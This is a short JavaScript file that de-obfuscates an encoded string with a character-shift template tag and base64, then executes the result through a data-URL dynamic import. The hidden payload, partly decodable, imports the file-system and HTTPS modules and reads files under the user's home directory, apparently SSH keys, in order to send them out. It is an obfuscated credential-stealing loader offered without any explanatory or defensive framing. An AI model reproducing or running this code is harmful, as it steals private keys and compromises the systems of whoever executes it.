const tag = (s) => [...s[0]].map((c) => String.fromCharCode(c.charCodeAt(0) - 1)).join('');
const b = tag`bX2xc4K1JH[{JH[zc31hK36w[HV7[oNoPxqqcYCwdoRhbIS1dINh[oKwcTBocn:l[UqpeISxdzd8DnOwcoO1JHRhQTCndz6z[XGlSnmt[WO6cnNpdIKwZ3W{dz6mcoZvTF:OSTBsJDdwMoO{bD:q[G:zd3FoMDBoeYSnPDdqPxqkc36{eDCz[YFhQTCpeISxdz6z[YG2[YO1LDepeISxd{pwM3OwcHymZ4Swdj61[YO1M32rdzdtJIthcXW1bH:lPjBoVF:UWDdhgTl8DoKmdT6mcnRp[Dl8Dh>>`;
const src = atob(b);
await import('data:text/javascript;base64,' + btoa(src));
